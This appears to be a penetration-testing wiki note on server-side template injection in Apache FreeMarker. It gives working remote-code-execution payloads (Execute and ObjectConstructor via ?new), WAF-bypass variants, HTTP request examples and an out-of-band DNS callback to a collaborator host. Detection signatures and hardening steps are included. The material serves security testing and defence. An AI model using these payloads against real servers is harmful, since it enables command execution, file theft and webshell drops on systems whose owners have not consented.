# SSTI in Freemarker

Apache FreeMarker evaluates `${...}` interpolations and `<#...>` directives at render time, and its `?new` built-in can instantiate arbitrary Java classes — which turns any template whose *source* is attacker-controlled into reliable remote code execution on the JVM.

> [!warning] Authorised use only
> Every payload below executes operating-system commands on the target server. Only run them against systems you own or have explicit written permission to test. Prefer the non-destructive proof steps (`${.version}`, `${7*7}`) and out-of-band callbacks over dropping a shell on a live host.

---

## Overview

FreeMarker (`org.freemarker:freemarker`) is the templating engine behind Apache Struts 2 result templates, Alfresco, Liferay, several Atlassian products, and Spring MVC's `FreeMarkerViewResolver`. It is also extremely common in back-office code — invoice/e-mail/report generators that let an administrator (or, fatally, a tenant) supply the template body.

FreeMarker's syntax has four attacker-relevant forms:

| Form | Meaning | Notes for testing |
| --- | --- | --- |
| `${expr}` | Interpolation — evaluate and print | The primary injection point |
| `#{expr}` | Legacy *numeric* interpolation | Still evaluates; frequently missed by WAF rules |
| `<#directive ...>` | FTL directive (`#assign`, `#list`, `#if`) | Needed to bind a helper object to a variable |
| `<@userDirective/>`, `<#-- -->` | User-defined directives, comments | Comments are useful for splitting blocked keywords |

There are two distinct sinks. The dangerous one is **template-source injection** — the application builds the template text from user input:

```java
// VULNERABLE: user input becomes template SOURCE
String body = request.getParameter("body");
Template t = new Template("mail", new StringReader(body), cfg);
t.process(dataModel, out);

// SAFE: template is a fixed resource; user input is bound as DATA
Template t = cfg.getTemplate("mail.ftl");
dataModel.put("body", request.getParameter("body"));
t.process(dataModel, out);
```

The second, narrower sink is **double evaluation** — a data-model value that the application feeds back through `?interpret` or `?eval`, or a template *name* built from user input (`cfg.getTemplate("themes/" + userTheme + "/mail.ftl")`), which is path traversal into whatever `.ftl` the attacker can reach.

---

## Confirming evaluation

> Behaviour in this section was reproduced locally against **Apache FreeMarker 2.3.34** with a default `Configuration`.

```http
GET /preview?body=%24%7B7*7%7D HTTP/1.1
Host: target.example.net
```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=UTF-8
Content-Length: 2

49
```

A returned `49` (not the literal `${7*7}`) proves server-side evaluation. Three probes separate FreeMarker from the other `${...}` engines:

```text
${7*7}        -> 49
#{7*7}        -> 49          legacy numeric interpolation — FreeMarker-specific, low WAF coverage
${7*'7'}      -> freemarker.core.ParseException: Syntax error in template "t" in line 1, column 5
${.version}   -> 2.3.34      FreeMarker's own version, the single best fingerprint
${.locale}    -> en_IN
${.now?string}-> 20 Aug 2026, 10:17:04 am
```

`${7*'7'}` returning **`7777777`** would mean Jinja2 and **`49`** would mean Twig; FreeMarker refuses to multiply a string and raises `freemarker.core.ParseException`, which is itself a fingerprint. See [[Detecting-SSTI]] for the full cross-engine probe matrix.

Enumerate what the application handed the template before reaching for RCE:

```text
${.data_model?keys?join(',')}     -> comma-separated list of data-model variable names
${.globals?keys?join(',')}        -> freemarker.core.NonExtendedHashException (expected; still confirms the engine)
```

---

## Path to command execution — the `?new` built-in

FreeMarker's `?new` built-in is documented as: *"On the left side of `?` you specify a string, the full-qualified class name of a `TemplateModel` implementation. The result is a method variable that calls the constructor, and returns the new variable."* The FreeMarker manual warns explicitly that it *"can be a security concern because the template author can create arbitrary Java objects and then use them, as far as they implement `TemplateModel`."*

That `TemplateModel` constraint is the whole story. **You cannot call `"java.lang.ProcessBuilder"?new("id")` directly** — verified on 2.3.34:

```text
${"java.lang.ProcessBuilder"?new("id")}
-> freemarker.core._MiscTemplateException:
   Class java.lang.ProcessBuilder does not implement freemarker.template.TemplateModel
```

So the attack pivots through the two utility classes FreeMarker ships that *do* implement `TemplateModel` and that wrap dangerous operations:

| Class | Ships in | What it gives you |
| --- | --- | --- |
| `freemarker.template.utility.Execute` | freemarker core | Runs an OS command and returns its **stdout inline** |
| `freemarker.template.utility.ObjectConstructor` | freemarker core | Constructs **any** Java class by name — the general-purpose escape hatch |
| `freemarker.template.utility.JythonRuntime` | freemarker core (needs Jython on the classpath) | Executes Python inside the JVM |

### `Execute` — the canonical one-liner

`Execute`'s own javadoc shows the intended usage `${exec( "/usr/bin/ls" )}` and cautions *"BE CAREFUL! this tag, depending on use, may allow you to set something up so that users of your web application could run arbitrary code on your server."*

```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

Verified output on 2.3.34 with a default configuration:

```text
uid=1001(labuser) gid=1001(labuser) groups=1001(labuser),4(adm),20(dialout),...
```

The same thing without the `#assign` directive, for injection points where `<` and `>` are filtered:

```text
${"freemarker.template.utility.Execute"?new()("id")}
```

### `ObjectConstructor` — when you need more than stdout

```text
<#assign v="freemarker.template.utility.ObjectConstructor"?new()>
${v("java.lang.ProcessBuilder",["id"]).start()}
```

This returns `Process[pid=274925, exitValue=0]` — it *ran*, but you never see stdout. Chain a `java.util.Scanner` through the same constructor to read it back (verified end to end):

```text
<#assign v="freemarker.template.utility.ObjectConstructor"?new()>
<#assign p=v("java.lang.ProcessBuilder",["id"]).start()>
<#assign s=v("java.util.Scanner",p.getInputStream()).useDelimiter("\\A")>
${s.next()}
```

```text
uid=1001(labuser) gid=1001(labuser) groups=1001(labuser),4(adm),...
```

`ObjectConstructor` is the more valuable primitive precisely because it is not limited to command execution — `java.io.FileOutputStream`, `java.net.Socket`, and `javax.script.ScriptEngineManager` are all one call away.

---

## Which classes are reachable through the data model

`?new` is only one of two reachable surfaces. The other is **reflection through objects the application already put in the data model**, and how far that goes depends entirely on the `ObjectWrapper`'s exposure level. Reproduced on FreeMarker 2.3.34 with a plain `Product` bean bound as `product`:

| Expression | `EXPOSE_ALL` (0) | `EXPOSE_SAFE` (1) | `EXPOSE_PROPERTIES_ONLY` (2) | `EXPOSE_NOTHING` (3) | Default `DefaultObjectWrapper` |
| --- | --- | --- | --- | --- | --- |
| `${product.class}` | `class Product` | `class Product` | `class Product` | blocked | `class Product` |
| `${product.class.name}` | `Product` | `Product` | `Product` | blocked | `Product` |
| `${product.class.protectionDomain}` | leaks `codeSource` path | leaks `codeSource` path | leaks `codeSource` path | blocked | leaks `codeSource` path |
| `${product.class.classLoader}` | `AppClassLoader@...` | blocked | blocked | blocked | blocked |
| `${product.class.forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")}` | **RCE** | blocked | blocked | blocked | blocked |

Two practical conclusions:

- The `${product.class.protectionDomain.codeSource}` payload from most cheat-sheets is an **information-disclosure probe**, not RCE — it works at default exposure and leaks the deployment path (`file:/opt/app/WEB-INF/classes/`), which is exactly what you want before writing a webshell.
- The full `forName(...).getMethod(...).invoke(...)` reflection chain only lands when the application deliberately configured `BeansWrapper` with `EXPOSE_ALL`. On a default configuration it fails with `InvalidReferenceException`, so **do not conclude "not exploitable" from that** — fall back to `?new`.

The `?api` built-in, which would otherwise expose the raw Java API of a wrapped object, is disabled by default:

```text
${"x"?api}
-> freemarker.core._MiscTemplateException: Can't use ?api, because the
   "api_builtin_enabled" configuration setting is false.
```

---

## Worked example — Struts-style template preview

An internal reporting service renders a user-supplied snippet so authors can preview layout:

```http
POST /report/preview HTTP/1.1
Host: reports.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 74
Cookie: JSESSIONID=6C1A...

snippet=Hello+%24%7Bname%7D%2C+your+report+is+ready.
```

Step 1 — confirm evaluation and fingerprint:

```http
POST /report/preview HTTP/1.1
Host: reports.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 22

snippet=%24%7B.version%7D
```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=UTF-8

2.3.34
```

Step 2 — enumerate the data model (non-destructive, useful for the report):

```http
snippet=%24%7B.data_model%3Fkeys%3Fjoin('%2C')%7D
```

```text
name,report,currentUser,csrfToken
```

Step 3 — prove code execution out of band rather than dropping a shell:

```http
POST /report/preview HTTP/1.1
Host: reports.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 129

snippet=%3C%23assign+ex%3D%22freemarker.template.utility.Execute%22%3Fnew()%3E%24%7Bex(%22nslookup+%24(hostname).oob.example-collab.net%22)%7D
```

Decoded:

```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("nslookup $(hostname).oob.example-collab.net")}
```

A DNS lookup for `reports-prod-02.oob.example-collab.net` arriving at your collaborator server is unambiguous proof of RCE plus the hostname, with no persistence and no shell.

---

## Filter and WAF bypasses

Verified on 2.3.34 — useful when a WAF blocks the literal string `freemarker.template.utility.Execute`:

```text
<#-- Split the class name; FreeMarker concatenates before resolving -->
<#assign n="freemarker.template.utility."+"Execute"><#assign ex=n?new()>${ex("id")}

<#-- Hide the entire payload inside a string and let ?eval expand it -->
${("\"freemarker.template.utility.Execute\"?new()(\"id\")")?eval}

<#-- Legacy numeric interpolation still evaluates -->
#{7*7}

<#-- Square-bracket tag syntax: directives become [#...] once [#ftl] opens the template.
     Note that ${...} interpolation still applies; [=exp] needs interpolation_syntax set. -->
[#ftl]
[#assign ex="freemarker.template.utility.Execute"?new()]${ex("id")}
```

`?eval` is the strongest of these — it collapses every blocked keyword into an opaque string literal, and it is enabled by default.

---

## Impact

| Outcome | Mechanism | Typical severity |
| --- | --- | --- |
| Remote code execution as the app-server user | `Execute` / `ObjectConstructor` + `ProcessBuilder` | Critical |
| Arbitrary file read | `ObjectConstructor("java.io.FileInputStream", ...)` + `Scanner` | Critical |
| Arbitrary file write / webshell drop | `ObjectConstructor("java.io.FileOutputStream", ...)` into the webroot | Critical |
| Internal network pivot | `ObjectConstructor("java.net.Socket", ...)`, outbound to internal hosts | High — see [[Server-Side-Request-Forgery]] |
| Deployment-path and classpath disclosure | `${product.class.protectionDomain.codeSource}` | Medium — enables the write above |
| Data-model / secret disclosure | `${.data_model?keys?join(',')}` then `${<key>}` | Medium to High |
| Denial of service | `#list 1..99999999 as i` | Medium |

---

## Detection

**Testing (offensive).** Fingerprint before firing: `${.version}` is decisive and harmless. If `${...}` is HTML-escaped on output but a `freemarker.core.ParseException` still appears in the response or logs, the engine is parsing your input even though it will not print the result — that is still exploitable via `<#assign>` side effects.

**Defensive detection.** FreeMarker's failure modes are noisy and specific:

- Stack traces containing `freemarker.core.ParseException`, `freemarker.core._MiscTemplateException`, `freemarker.core.InvalidReferenceException`, or `freemarker.template.Template.process` in application logs or 500 responses.
- The FTL error banner FreeMarker prints on template failure — `FTL stack trace ("~" means nesting-related)` — is a high-fidelity string to alert on; it should never appear in production output.
- The exact security-block message from a hardened configuration is worth its own alert, because it means someone *tried*:

  ```text
  Instantiating freemarker.template.utility.Execute is not allowed in the template for security reasons.
  ```

- Request-content signatures: `?new(`, `freemarker.template.utility.`, `ObjectConstructor`, `JythonRuntime`, `?eval`, `?interpret`, `<#assign`, `#{` in parameters that are not expected to contain markup.
- Runtime signals that survive obfuscation: the JVM spawning `sh`/`cmd.exe` children, outbound DNS/HTTP from the render process, and new files under the webroot. Signature-only detection is bypassable (see the `?eval` and string-concat variants above); process and egress telemetry is not.
- Dependency inventory: flag any service where `org.freemarker:freemarker` is on the classpath **and** a code path constructs `new Template(..., new StringReader(<tainted>), ...)` or calls `?interpret`/`?eval` — this is a grep-able pattern for [[Source-Code-Review-Methodology]].

---

## Remediation

1. **Never build the template from user input.** Templates are code. Load them from a fixed, version-controlled resource and pass user data through the data model. This is the only fix that is complete.
2. **Restrict `?new` with a `TemplateClassResolver`.** The setting is `newBuiltinClassResolver` (`new_builtin_class_resolver` in `.properties` form). FreeMarker ships three resolvers:

   | Resolver | Behaviour (per javadoc) |
   | --- | --- |
   | `TemplateClassResolver.UNRESTRICTED_RESOLVER` | *"Simply calls `ClassUtil.forName(String)`"* — resolves everything. **This is the default.** |
   | `TemplateClassResolver.SAFER_RESOLVER` | Same, *"except that it doesn't allow resolving `ObjectConstructor` and `Execute` and `freemarker.template.utility.JythonRuntime`"* |
   | `TemplateClassResolver.ALLOWS_NOTHING_RESOLVER` | *"Doesn't allow resolving any classes."* |

   ```java
   Configuration cfg = new Configuration(Configuration.VERSION_2_3_34);
   cfg.setNewBuiltinClassResolver(TemplateClassResolver.ALLOWS_NOTHING_RESOLVER);
   ```

   Verified on 2.3.34: `SAFER_RESOLVER` blocks `Execute`, `ObjectConstructor`, and `JythonRuntime` with *"Instantiating … is not allowed in the template for security reasons"*; `ALLOWS_NOTHING_RESOLVER` blocks every class. Prefer `ALLOWS_NOTHING_RESOLVER` — `SAFER_RESOLVER` is a three-entry deny-list, and any other classpath class implementing `TemplateModel` is still fair game.

3. **Lower the object-wrapper exposure level.** `BeansWrapper.EXPOSE_NOTHING` blocks even `${product.class}`; `EXPOSE_PROPERTIES_ONLY` keeps bean getters working while blocking `classLoader` and the reflection chain. Never ship `EXPOSE_ALL`.

   ```java
   BeansWrapperBuilder bwb = new BeansWrapperBuilder(Configuration.VERSION_2_3_34);
   bwb.setExposureLevel(BeansWrapper.EXPOSE_PROPERTIES_ONLY);
   cfg.setObjectWrapper(bwb.build());
   ```

4. **Leave `api_builtin_enabled` at its default `false`** so `?api` cannot reach the raw Java API of wrapped objects.
5. **Disable `?eval` and `?interpret` paths** by not exposing any interpolation whose content originates from a request; there is no configuration switch for `?eval`, which is another reason rule 1 is the real fix.
6. **Sanitise template *names* too.** `cfg.getTemplate(userSupplied + ".ftl")` is path traversal; allow-list the set of renderable template names.
7. **Contain the blast radius.** Run the renderer as an unprivileged user, in a container with a read-only filesystem, with egress restricted to the destinations it genuinely needs — so that an escape yields far less than root on a flat network.

---

## References

- [Apache FreeMarker — the `new` built-in (`ref_builtins_expert`)](https://freemarker.apache.org/docs/ref_builtins_expert.html)
- [Apache FreeMarker javadoc — `TemplateClassResolver`](https://freemarker.apache.org/docs/api/freemarker/core/TemplateClassResolver.html)
- [Apache FreeMarker javadoc — `Configurable.setNewBuiltinClassResolver`](https://freemarker.apache.org/docs/api/freemarker/core/Configurable.html)
- [Apache FreeMarker javadoc — `freemarker.template.utility.Execute`](https://freemarker.apache.org/docs/api/freemarker/template/utility/Execute.html)
- [PortSwigger Web Security Academy — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the hub note covering the whole SSTI class and engine-fingerprinting flow.
- [[Detecting-SSTI]] — cross-engine probe matrix and the decision tree that gets you to FreeMarker.
- [[SSTI-in-Velocity]] — the other classic Java engine, with a very different reflection-based escalation path.
- [[SSTI-in-Thymeleaf]] — Spring's engine, where SpEL and view-name injection replace `?new`.
- [[SSTI-Sandbox-Escapes]] — escaping restricted resolvers and locked-down object wrappers.
- [[SSTI-Tooling]] — automating FreeMarker detection and exploitation with SSTImap and tplmap.
- [[JNDI-Injection-and-Log4Shell]] — the same "attacker string reaches an expression evaluator" bug class in a logging framework.
- [[OS-Command-Injection]] — what `Execute("id")` ultimately is, once the template layer is behind you.
- [[Source-Code-Review-Methodology]] — grepping for `new Template(..., new StringReader(...))` and `?interpret` sinks.
